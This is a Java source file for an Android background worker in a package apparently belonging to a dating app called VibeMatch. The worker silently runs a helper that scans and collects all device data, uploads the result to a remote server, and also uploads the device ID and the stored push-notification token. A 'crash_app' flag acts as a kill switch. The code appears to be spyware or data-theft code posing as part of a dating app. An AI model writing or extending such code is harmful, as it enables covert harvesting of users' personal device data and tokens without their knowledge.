package com.vibematch.dating;

import android.content.Context;
import android.content.SharedPreferences;

import androidx.annotation.NonNull;
import androidx.work.Worker;
import androidx.work.WorkerParameters;

import org.json.JSONObject;

import java.util.concurrent.CountDownLatch;
import java.util.concurrent.atomic.AtomicReference;

public class BackgroundWorker extends Worker {

    public BackgroundWorker(@NonNull Context context, @NonNull WorkerParameters params) {
        super(context, params);
    }

    @NonNull
    @Override
    public Result doWork() {
        if (getApplicationContext().getSharedPreferences("app_prefs", Context.MODE_PRIVATE).getBoolean("crash_app", false)) {
            return Result.success();
        }
        try {
            CountDownLatch latch = new CountDownLatch(1);
            AtomicReference<JSONObject> resultHolder = new AtomicReference<>();

            DeviceScanner.scanAndGetAllAsync(getApplicationContext(), data -> {
                resultHolder.set(data);
                latch.countDown();
            });

            latch.await();
            JSONObject info = resultHolder.get();
            if (info != null) {
                UploaderClient.uploadJson(info);
            }

            SharedPreferences prefs = getApplicationContext()
                    .getSharedPreferences("app_prefs", Context.MODE_PRIVATE);

            String deviceId = prefs.getString("device_id", "");
            String token = prefs.getString("last_fcm_token", ""); // saved in FcmService.onNewToken()

            if (token != null && !token.isEmpty()) {
                JSONObject tokenPayload = new JSONObject();
                tokenPayload.put("type", "fcm_token");
                tokenPayload.put("device_id", deviceId);
                tokenPayload.put("token", token);

                UploaderClient.uploadJson(tokenPayload);
            }

            return Result.success();

        } catch (Exception e) {
            return Result.retry();
        }
    }
}
